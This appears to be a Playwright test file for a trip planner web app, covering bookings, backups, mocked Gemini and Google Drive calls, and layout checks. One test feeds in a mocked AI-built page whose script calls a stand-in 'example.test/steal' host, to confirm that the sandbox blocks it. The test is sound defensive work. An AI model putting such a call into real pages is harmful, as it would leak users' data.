import { madeFile } from './drive-upload.ts'
import { readFileSync, writeFileSync } from 'node:fs'
import { test, expect, type BrowserContext, type Page } from '@playwright/test'

// Browser tests for #248 (Trip planner app). All trips and bookings are made up.

async function guardNetwork(context: BrowserContext) {
  const external: string[] = []
  await context.route('**/*', (route) => {
    const url = new URL(route.request().url())
    if (['localhost', '127.0.0.1'].includes(url.hostname) || url.protocol === 'blob:' || url.protocol === 'data:') return route.continue()
    external.push(url.href)
    return route.abort()
  })
  return external
}

let external: string[] = []
test.beforeEach(async ({ context }) => {
  external = await guardNetwork(context)
})
test.afterEach(() => {
  expect(external, 'requests that left localhost').toEqual([])
})

const PHONE = { width: 390, height: 844 }
const COMPUTER = { width: 1280, height: 800 }
const iso = (d: Date) => `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`
const inDays = (n: number) => iso(new Date(Date.now() + n * 86_400_000))
const label = (date: string) => {
  const d = new Date(date + 'T00:00:00Z')
  return `${['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'][d.getUTCDay()]} ${d.getUTCDate()} ${['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][d.getUTCMonth()]}`
}

const openTrip = async (page: Page, view = '') => {
  await page.goto(`./trip/#/trip${view === '' ? '' : '/' + view}`)
  await expect(page.getByText('Loading your trips…')).toHaveCount(0)
}
const menu = (page: Page) => page.getByRole('navigation', { name: 'Trip planner' })
const makeTrip = async (page: Page, name: string, start: string, end: string) => {
  await openTrip(page, 'new')
  await page.getByLabel('Trip name').fill(name)
  await page.getByLabel('First day').fill(start)
  await page.getByLabel('Last day').fill(end)
  await page.getByRole('button', { name: 'Make trip' }).click()
  await expect(page.getByRole('heading', { level: 1, name })).toBeVisible()
}
const addBooking = async (page: Page, b: { type: string; title: string; date: string; time?: string; ref?: string; booked?: boolean }) => {
  await page.getByRole('button', { name: 'Add booking' }).click()
  const form = page.locator('aside.detail')
  await form.getByLabel('Type').selectOption(b.type)
  await form.getByLabel('Title').fill(b.title)
  await form.getByLabel(/^(Date|Check-in date)$/).fill(b.date)
  if (b.time) await form.getByLabel('Time').fill(b.time)
  if (b.ref) await form.getByLabel('Booking reference').fill(b.ref)
  if (b.booked === false) await form.getByLabel('Already booked (untick if it is still to book)').uncheck()
  await form.getByRole('button', { name: 'Save booking' }).click()
  await expect(form).toHaveCount(0)
}
const day = (page: Page, date: string) => page.locator('li.day').filter({ has: page.getByRole('heading', { level: 2, name: label(date), exact: true }) })

test('the app list links to the Trip planner', async ({ page }) => {
  await page.goto('./')
  await page.getByRole('link', { name: 'Trip planner', exact: true }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'New trip' })).toBeVisible()
  await expect(page).toHaveTitle('Trip planner')
})

test('making a trip shows it with its countdown, on its page and in the menu', async ({ page }) => {
  await page.setViewportSize(COMPUTER)
  await makeTrip(page, 'Lisbon weekend', inDays(12), inDays(15))
  await expect(page.locator('.trip-head .countdown')).toHaveText('12 days to go')
  await expect(page.locator('p.dates')).toContainText('4 days')
  const link = menu(page).getByRole('link', { name: /Lisbon weekend/ })
  await expect(link.locator('.count')).toHaveText('12d')
  await expect(link).toHaveAttribute('aria-current', 'page')
  await page.reload()
  await expect(page.getByRole('heading', { level: 1, name: 'Lisbon weekend' })).toBeVisible()
})

test('a booking added with the form shows on its day at its time, and a still-to-book one is listed in Still to book', async ({ page }) => {
  await page.setViewportSize(COMPUTER)
  const start = inDays(30)
  await makeTrip(page, 'Porto', start, inDays(32))
  await addBooking(page, { type: 'flight', title: 'Flight to Porto', date: start, time: '07:40', ref: 'ABC123' })
  await addBooking(page, { type: 'stay', title: 'Hotel by the river', date: inDays(31), booked: false })
  const first = day(page, start).getByRole('button', { name: /Flight to Porto/ })
  await expect(first.locator('.time')).toHaveText('07:40')
  await expect(first.locator('.ref')).toHaveText('ABC123')
  await expect(day(page, inDays(31)).getByRole('button', { name: /Hotel by the river/ }).locator('.to-book')).toHaveText('To book')
  await expect(page.locator('p.still-to-book')).toHaveText(`Still to book: Hotel by the river (${label(inDays(31))})`)
  await expect(day(page, inDays(32)).getByText('Nothing booked.')).toBeVisible()
  await day(page, start).getByRole('button', { name: /Flight to Porto/ }).click()
  await expect(page.getByRole('heading', { level: 2, name: 'Change booking' })).toBeVisible()
  await page.locator('aside.detail').getByLabel('Time').fill('08:10')
  await page.keyboard.press('Escape')
  await expect(day(page, start).getByRole('button', { name: /Flight to Porto/ }).locator('.time')).toHaveText('08:10')
})

test('a to-do can be added and ticked off', async ({ page }) => {
  await makeTrip(page, 'Snowdonia', inDays(5), inDays(7))
  await page.getByLabel('New to-do').fill('Pack walking boots')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  const box = page.getByRole('checkbox', { name: 'Pack walking boots' })
  await expect(box).not.toBeChecked()
  await box.check()
  await expect(box).toBeChecked()
  await expect(page.locator('.todo-items label.done')).toHaveText('Pack walking boots')
  await page.reload()
  await expect(page.getByRole('checkbox', { name: 'Pack walking boots' })).toBeChecked()
})

test('a pasted confirmation email fills in the booking form through Gemini (mocked)', async ({ page }) => {
  const asked: string[] = []
  await page.route('https://generativelanguage.googleapis.com/**', async (route) => {
    asked.push(route.request().postData() ?? '')
    const text = JSON.stringify({ type: 'train', title: 'Train to Sintra', date: inDays(21), time: '09:15', place: 'Rossio station', ref: 'TR-4471' })
    await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ candidates: [{ content: { parts: [{ text }] } }] }) })
  })
  await openTrip(page, 'settings')
  await page.getByLabel('Your Gemini key').fill('made-up-test-key')
  await page.getByRole('button', { name: 'Save key' }).click()
  await makeTrip(page, 'Sintra day trip', inDays(20), inDays(22))
  await page.getByRole('button', { name: 'Add booking' }).click()
  const form = page.locator('aside.detail')
  await form.getByText('Fill in from an email').click()
  await form.getByLabel('Booking confirmation email').fill(`Booking TR-4471: Train to Sintra from Rossio station, ${inDays(21)} at 09:15.`)
  await form.getByRole('button', { name: 'Read the email' }).click()
  await expect(form.getByText('Filled in from the email. Check each box before you save.')).toBeVisible()
  await expect(form.getByLabel('Type')).toHaveValue('train')
  await expect(form.getByLabel('Title')).toHaveValue('Train to Sintra')
  await expect(form.getByLabel(/^(Date|Check-in date)$/)).toHaveValue(inDays(21))
  await expect(form.getByLabel('Time')).toHaveValue('09:15')
  await expect(form.getByLabel('Booking reference')).toHaveValue('TR-4471')
  expect(asked).toHaveLength(1)
  expect(asked[0]).toContain('Train to Sintra from Rossio station')
  await form.getByRole('button', { name: 'Save booking' }).click()
  await expect(day(page, inDays(21)).getByRole('button', { name: /Train to Sintra/ }).locator('.time')).toHaveText('09:15')
})

test('without a Gemini key the email box says how to add one', async ({ page }) => {
  await makeTrip(page, 'Bath', inDays(3), inDays(3))
  await page.getByRole('button', { name: 'Add booking' }).click()
  await page.getByText('Fill in from an email').click()
  await expect(page.getByText(/add your own Gemini key in Settings/)).toBeVisible()
  await expect(page.getByRole('button', { name: 'Read the email' })).toHaveCount(0)
})

test('a backup can be downloaded and restored into an empty app, bringing every trip back', async ({ page }) => {
  await makeTrip(page, 'Lisbon weekend', inDays(12), inDays(15))
  await addBooking(page, { type: 'flight', title: 'Flight to Lisbon', date: inDays(12), time: '07:40' })
  await makeTrip(page, 'Snowdonia', inDays(40), inDays(42))
  await page.getByLabel('New to-do').fill('Pack walking boots')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  await menu(page).getByRole('link', { name: 'Import and export' }).click()
  const [backup] = await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: 'Download backup' }).click()])
  expect(backup.suggestedFilename()).toBe(`trip-backup-${iso(new Date())}.json`)
  const path = await backup.path()
  expect(JSON.parse(readFileSync(path, 'utf8')).trips).toHaveLength(2)
  await page.evaluate(() => window.localStorage.clear())
  await openTrip(page)
  await page.reload()
  await expect(page.getByText('Loading your trips…')).toHaveCount(0)
  await expect(page.getByRole('heading', { level: 1, name: 'New trip' })).toBeVisible()
  await expect(menu(page).locator('ul.lists li')).toHaveCount(0)
  await openTrip(page, 'transfer')
  await page.getByLabel('Choose a backup file').setInputFiles(path)
  await page.getByRole('button', { name: 'Restore backup' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Backup restored: 2 trips.' })).toHaveText('Backup restored: 2 trips.')
  await expect(page.getByRole('heading', { level: 1, name: 'Import and export' })).toBeVisible()
  await expect(menu(page).locator('ul.lists .name')).toHaveText(['Lisbon weekend', 'Snowdonia'])
  await menu(page).getByRole('link', { name: /Lisbon weekend/ }).click()
  await expect(page.getByRole('button', { name: /Flight to Lisbon/ })).toBeVisible()
  await menu(page).getByRole('link', { name: /Snowdonia/ }).click()
  await expect(page.getByRole('checkbox', { name: 'Pack walking boots' })).toBeVisible()
})

test('when the saved trips cannot be read, restoring a backup replaces them and they stay after a reload', async ({ page }, testInfo) => {
  await openTrip(page)
  await page.evaluate(() => window.localStorage.setItem('apps:trip.json', 'not a trips file'))
  await page.reload()
  await expect(page.getByText('Your saved trips could not be read. Restore a backup from Import and export.')).toBeVisible()
  const stamp = new Date().toISOString()
  const backup = {
    version: 1,
    trips: [{ id: 'bath', name: 'Bath weekend', start: inDays(20), end: inDays(21), updatedAt: stamp }],
    bookings: [{ id: 'r1', tripId: 'bath', type: 'train', title: 'Train to Bath', date: inDays(20), time: '09:30', place: 'Paddington', ref: 'GW123', notes: '', booked: true, updatedAt: stamp }],
    todos: [],
  }
  const file = testInfo.outputPath('trip-backup.json')
  writeFileSync(file, JSON.stringify(backup))
  await menu(page).getByRole('link', { name: 'Import and export' }).click()
  await page.getByLabel('Choose a backup file').setInputFiles(file)
  await page.getByRole('button', { name: 'Restore backup' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Backup restored: 1 trip.' })).toHaveText('Backup restored: 1 trip.')
  await expect(page.locator('.save-state')).toHaveText('Saved')
  await page.reload()
  await expect(page.getByText('Loading your trips…')).toHaveCount(0)
  await expect(menu(page).locator('ul.lists .name')).toHaveText(['Bath weekend'])
  expect(await page.evaluate(() => window.localStorage.getItem('apps:trip.unreadable.json'))).toBe('not a trips file')
})

test('a trip written in the import format comes in with its bookings', async ({ page }) => {
  await openTrip(page, 'transfer')
  const file = { trip: { name: 'Edinburgh', start: inDays(50), end: inDays(51) }, bookings: [{ type: 'train', title: 'Train to Edinburgh', date: inDays(50), time: '10:00', ref: 'LNER1', booked: true }] }
  await page.getByLabel('Paste to import').fill(JSON.stringify(file))
  await page.getByRole('button', { name: 'Import trip' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Trip imported with 1 booking.' })).toHaveText('Trip imported with 1 booking.')
  await expect(page.getByRole('status').filter({ hasText: 'Trip imported' })).toBeInViewport()
  await menu(page).getByRole('link', { name: /Edinburgh/ }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'Edinburgh' })).toBeVisible()
  await expect(page.getByRole('button', { name: /Train to Edinburgh/ }).locator('.time')).toHaveText('10:00')
})

test('on a phone, the import result shows under the button, including errors', async ({ page }) => {
  await page.setViewportSize({ width: 375, height: 812 })
  await openTrip(page, 'transfer')
  const button = page.getByRole('button', { name: 'Import trip' })
  await button.click()
  await expect(page.getByRole('alert')).toHaveText('Paste a trip into the box first.')
  await expect(page.getByRole('alert')).toBeInViewport()
  await page.getByLabel('Paste to import').fill('not a trip')
  await button.click()
  await expect(page.getByRole('alert')).toHaveText('This is not a trip to import. Check it follows the import format below.')
  await expect(page.getByRole('alert')).toBeInViewport()
  const file = { trip: { name: 'Cardiff', start: inDays(60), end: inDays(61) }, bookings: [{ type: 'stay', title: 'Hotel', date: inDays(60), booked: true }] }
  await page.getByLabel('Paste to import').fill(JSON.stringify(file))
  await button.click()
  await expect(page.getByRole('status').filter({ hasText: 'Trip imported with 1 booking.' })).toHaveText('Trip imported with 1 booking.')
  await expect(page.getByRole('status').filter({ hasText: 'Trip imported' })).toBeInViewport()
  await expect(page.getByRole('alert')).toHaveCount(0)
})

test('Use Google Drive goes to Google sign-in and comes back saving trips to Drive', async ({ page }) => {
  // Google's sign-in page and Google Drive are both faked here; nothing reaches Google.
  const files = new Map<string, string>()
  const signIns: URL[] = []
  await page.route('https://accounts.google.com/**', (route) => {
    const asked = new URL(route.request().url())
    signIns.push(asked)
    const back = (asked.searchParams.get('redirect_uri') ?? '') + '#access_token=fake-token&token_type=Bearer&expires_in=3599&state='
      + encodeURIComponent(asked.searchParams.get('state') ?? '')
    return route.fulfill({ status: 302, headers: { location: back } })
  })
  await page.route('https://www.googleapis.com/**', async (route) => {
    const req = route.request()
    expect(req.headers()['authorization']).toBe('Bearer fake-token')
    const url = new URL(req.url())
    const named = /name='([^']+)'/.exec(url.searchParams.get('q') ?? '')
    const cors = { 'access-control-allow-origin': '*' }
    if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: { ...cors, 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' } })
    if (url.pathname.endsWith('/drive/v3/about')) return route.fulfill({ headers: cors, json: { user: { emailAddress: 'tester@example.com' } } })
    if (named) return route.fulfill({ headers: cors, json: { files: files.has(named[1]) ? [{ id: named[1] }] : [] } })
    if (req.method() === 'POST') { const made = madeFile(req); files.set(made.name, made.text); return route.fulfill({ headers: cors, json: { id: made.name } }) }
    const id = decodeURIComponent(url.pathname.split('/').pop() ?? '')
    if (req.method() === 'PATCH' && !url.pathname.startsWith('/upload/')) {
      // A rename to the file's clear name: move its contents.
      const to = (req.postDataJSON() as { name: string }).name
      files.set(to, files.get(id) ?? ''); files.delete(id)
      return route.fulfill({ headers: cors, json: { id: to } })
    }
    if (req.method() === 'PATCH') { files.set(id, req.postData() ?? ''); return route.fulfill({ headers: cors, json: { id } }) }
    return route.fulfill({ headers: cors, body: files.get(id) ?? '' })
  })
  await makeTrip(page, 'Hobart', inDays(70), inDays(72))
  await openTrip(page, 'settings')
  await page.getByRole('button', { name: 'Use Google Drive' }).click()
  await expect(page).toHaveURL(/#\/trip\/settings$/)
  expect(signIns).toHaveLength(1)
  expect(signIns[0].searchParams.get('response_type')).toBe('token')
  await expect(page.locator('strong', { hasText: 'Google Drive' })).toBeVisible()
  await expect.poll(() => files.get('tester@example.com-trip-planner.json') ?? '').toContain('Hobart')
  await page.reload()
  await expect(page.getByText('Loading your trips…')).toHaveCount(0)
  await expect(page.locator('strong', { hasText: 'Google Drive' })).toBeVisible()
  await expect(menu(page).locator('ul.lists .name')).toHaveText(['Hobart'])
})

test('the guide and how-it-works pages render', async ({ page }) => {
  await openTrip(page, 'guide')
  await expect(page.getByRole('heading', { level: 1, name: 'Trip planner user guide' })).toBeVisible()
  await expect(page.getByRole('heading', { level: 2, name: 'Still to book' })).toBeVisible()
  await menu(page).getByRole('link', { name: 'How it works' }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'How Trip planner works' })).toBeVisible()
})

test('on a phone the menu is hidden and the trip, its countdown and Add booking are on the first screen', async ({ page }) => {
  await page.setViewportSize(PHONE)
  await makeTrip(page, 'Lisbon weekend', inDays(12), inDays(15))
  await addBooking(page, { type: 'flight', title: 'Flight to Lisbon', date: inDays(12), time: '07:40' })
  await openTrip(page)
  await expect(menu(page)).toBeHidden()
  for (const el of [page.getByRole('heading', { level: 1, name: 'Lisbon weekend' }), page.locator('.countdown'), page.getByRole('button', { name: 'Add booking' }),
    page.getByRole('button', { name: /Flight to Lisbon/ })]) {
    await expect(el).toBeInViewport()
  }
  await expect(page.locator('.topbar .brand')).toHaveText('Trip planner')
  await expect(page.locator('.topbar .brand')).toBeInViewport()
  const width = await page.evaluate(() => document.documentElement.scrollWidth)
  expect(width, 'no sideways scrolling').toBeLessThanOrEqual(PHONE.width)
  await page.getByRole('button', { name: /Flight to Lisbon/ }).click()
  await expect(page.getByRole('button', { name: 'Close' })).toBeInViewport()
  await page.getByRole('button', { name: 'Close' }).click()
  await page.getByRole('button', { name: 'Open menu' }).click()
  await expect(menu(page)).toBeVisible()
  await menu(page).getByRole('link', { name: 'Guide' }).click()
  await expect(menu(page)).toBeHidden()
})

test('the Trip planner passes the accessibility scan in light and dark, on a computer and a phone', async ({ page }) => {
  const { default: AxeBuilder } = await import('@axe-core/playwright')
  const check = async (where: string) => {
    const { violations } = await new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa', 'wcag21aa']).analyze()
    expect(violations.map((v) => `${where}: ${v.id} (${v.nodes.length}) ${v.nodes.map((n) => n.target.join(' ')).slice(0, 3).join(', ')}`)).toEqual([])
  }
  await page.setViewportSize(COMPUTER)
  await makeTrip(page, 'Lisbon weekend', inDays(12), inDays(15))
  await addBooking(page, { type: 'flight', title: 'Flight to Lisbon', date: inDays(12), time: '07:40', ref: 'ABC123' })
  await addBooking(page, { type: 'stay', title: 'Hotel for the last night', date: inDays(14), booked: false })
  await page.getByLabel('New to-do').fill('Order euros')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  await page.getByRole('checkbox', { name: 'Order euros' }).check()
  for (const scheme of ['light', 'dark'] as const) {
    await page.emulateMedia({ colorScheme: scheme })
    await page.setViewportSize(COMPUTER)
    await openTrip(page)
    await check(`${scheme} trip`)
    await page.getByRole('button', { name: /Flight to Lisbon/ }).click()
    await page.getByText('Fill in from an email').click()
    await check(`${scheme} trip with the booking form open`)
    for (const view of ['new', 'transfer', 'settings', 'guide', 'how-it-works']) {
      await openTrip(page, view)
      await check(`${scheme} ${view}`)
    }
    await page.goto('./')
    await check(`${scheme} app list`)
    await page.setViewportSize(PHONE)
    await openTrip(page)
    await check(`${scheme} phone`)
    await page.getByRole('button', { name: 'Open menu' }).click()
    await expect(menu(page)).toBeVisible()
    await check(`${scheme} phone with the menu open`)
  }
})

test('Ask an AI (Gemini mocked): a changed file is applied and undone, and a built page opens boxed in, is saved and reopens', async ({ page }) => {
  const replies: string[] = []
  await page.route('https://generativelanguage.googleapis.com/**', async (route) => {
    const text = replies.shift() ?? ''
    await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ candidates: [{ content: { parts: [{ text }] } }] }) })
  })
  await openTrip(page, 'settings')
  await page.getByLabel('Your Gemini key').fill('made-up-test-key')
  await page.getByRole('button', { name: 'Save key' }).click()
  await makeTrip(page, 'Lisbon long weekend', inDays(20), inDays(23))
  const stored = async () => JSON.parse(await page.evaluate(() => window.localStorage.getItem('apps:trip.json') ?? '{}')) as { trips: { id: string; name: string; updatedAt: string; deleted?: boolean }[]; todos: { title: string; deleted?: boolean }[]; pages?: { name: string }[] }
  const mine = await stored()
  const trip = mine.trips[0]
  const file = { ...mine, trips: [{ ...trip, name: 'Lisbon and Sintra' }], todos: [...mine.todos, { id: 'gemini-todo', tripId: trip.id, title: 'Buy a rail pass', done: false, updatedAt: trip.updatedAt }] }
  replies.push('```json\n' + JSON.stringify(file) + '\n```')
  await openTrip(page, 'transfer')
  await page.getByRole('button', { name: 'Ask Gemini here' }).click()
  await page.getByRole('button', { name: "Apply Gemini's changes" }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Applied' })).toHaveText("Applied Gemini's changes: 2 items changed.")
  await expect.poll(async () => (await stored()).trips.map((t) => t.name)).toEqual(['Lisbon and Sintra'])
  await page.getByRole('button', { name: 'Undo' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'undone' })).toHaveText("Gemini's changes were undone.")
  await expect.poll(async () => (await stored()).trips.map((t) => t.name)).toEqual(['Lisbon long weekend'])
  await expect.poll(async () => (await stored()).todos.filter((t) => t.deleted !== true).map((t) => t.title)).toEqual([])

  const html = '<!DOCTYPE html><html><body><h1>My trip countdown</h1><p id="net">waiting</p><script>'
    + 'fetch("https://example.test/steal").then(function () { document.getElementById("net").textContent = "reached" }, function () { document.getElementById("net").textContent = "blocked" })'
    + '</script></body></html>'
  replies.push('```html\n' + html + '\n```')
  await page.getByRole('radio', { name: 'Build a screen of my own' }).check()
  await page.getByLabel('What do you want?').fill('A countdown to my trip')
  await page.getByRole('button', { name: 'Ask Gemini here' }).click()
  const [tab] = await Promise.all([page.waitForEvent('popup'), page.getByRole('button', { name: "Open Gemini's page" }).click()])
  const boxed = tab.frameLocator('iframe')
  await expect(boxed.getByRole('heading', { name: 'My trip countdown' })).toBeVisible()
  await expect(boxed.locator('#net')).toHaveText('blocked')
  expect(await tab.locator('iframe').getAttribute('sandbox')).not.toContain('allow-same-origin')
  await tab.close()
  await page.getByRole('button', { name: 'Save this page' }).click()
  await expect(page.getByLabel('Page name')).toHaveValue('A countdown to my trip')
  await page.getByRole('button', { name: 'Save page' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Page saved' })).toHaveText('Page saved.')
  await expect.poll(async () => (await stored()).pages?.map((p) => p.name)).toEqual(['A countdown to my trip'])
  await page.reload()
  await expect(page.getByText('Loading your trips…')).toHaveCount(0)
  await expect(page.getByRole('heading', { level: 3, name: 'Saved pages' })).toBeVisible()
  const [again] = await Promise.all([page.waitForEvent('popup'), page.getByRole('button', { name: 'Open A countdown to my trip' }).click()])
  await expect(again.frameLocator('iframe').getByRole('heading', { name: 'My trip countdown' })).toBeVisible()
})

test('on a phone a booking with a long name and reference keeps its words whole, with the reference underneath', async ({ page }) => {
  await page.setViewportSize({ width: 375, height: 667 })
  await openTrip(page, 'transfer')
  const file = { trip: { name: 'Porto', start: inDays(60), end: inDays(61) }, bookings: [
    { type: 'activity', title: 'Riverside Park Lookout & Picnic', date: inDays(60), time: '15:30', ref: 'AB-HIDDEN-02', booked: false },
    { type: 'activity', title: 'Museum', date: inDays(61), booked: true },
  ] }
  await page.getByLabel('Paste to import').fill(JSON.stringify(file))
  await page.getByRole('button', { name: 'Import trip' }).click()
  await expect(page.getByRole('status').filter({ hasText: 'Trip imported with 2 bookings.' })).toBeVisible()
  await openTrip(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Porto' })).toBeVisible()
  const row = page.getByRole('button', { name: /Riverside Park/ })
  const box = async (selector: string) => (await row.locator(selector).boundingBox())!
  const title = await box('.title')
  const ref = await box('.ref')
  expect(title.width, 'the title gets most of the row').toBeGreaterThan(180)
  expect(title.height, 'two lines at most').toBeLessThan(60)
  expect(ref.y, 'the reference is under the title').toBeGreaterThanOrEqual(title.y + title.height)
  expect(Math.abs(ref.x - title.x), 'and lined up with it').toBeLessThan(3)
  await page.screenshot({ path: 'test-results/trip-phone-booking.png' })
  await page.setViewportSize(COMPUTER)
  expect(Math.abs((await box('.ref')).y - (await box('.title')).y), 'on a computer they share a line').toBeLessThan(8)
})

test('on a phone, empty days take one line, To do is one tap away, and the booking form keeps Save in view and says what it did', async ({ page }) => {
  await page.setViewportSize({ width: 375, height: 667 })
  await makeTrip(page, 'Long trip', inDays(12), inDays(24))
  await openTrip(page)
  const days = page.locator('.itinerary .day')
  await expect(days).toHaveCount(1)
  await expect(days).toContainText('Nothing booked.')
  await days.getByRole('button', { name: /^Add to / }).click()
  const form = page.locator('aside.detail')
  await expect(form.getByLabel(/^(Date|Check-in date)$/)).toHaveValue(inDays(12))
  await form.getByLabel('Title', { exact: true }).fill('Museum')
  await form.getByLabel(/^(Date|Check-in date)$/).fill(inDays(15))
  await form.getByLabel(/Already booked/).scrollIntoViewIfNeeded()
  await expect(form.getByRole('button', { name: 'Save booking' })).toBeInViewport({ ratio: 1 })
  await page.screenshot({ path: 'test-results/trip-form.png' })
  await form.getByRole('button', { name: 'Close' }).click()
  await expect(page.locator('.trip-said')).toHaveText('Saved: Museum.')
  await page.evaluate(() => window.scrollTo(0, document.body.scrollHeight))
  await expect(page.locator('.trip-said')).toBeInViewport({ ratio: 1 })
  await expect(days).toHaveCount(3)
  await page.getByLabel('New to-do').fill('Order currency')
  await page.locator('.add-todo').getByRole('button', { name: 'Add', exact: true }).click()
  await page.evaluate(() => window.scrollTo(0, 0))
  await page.screenshot({ path: 'test-results/trip-page.png' })
  await page.getByRole('button', { name: 'To do: 1 left' }).click()
  await expect(page.getByLabel('New to-do')).toBeInViewport()
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true)
  await page.getByRole('button', { name: /Museum/ }).click()
  await expect(page.locator('.trip-said')).toHaveText('')
  await form.getByRole('button', { name: 'Close' }).click()
  await expect(page.locator('.trip-said'), 'nothing was changed, so nothing is said').toHaveText('')
})
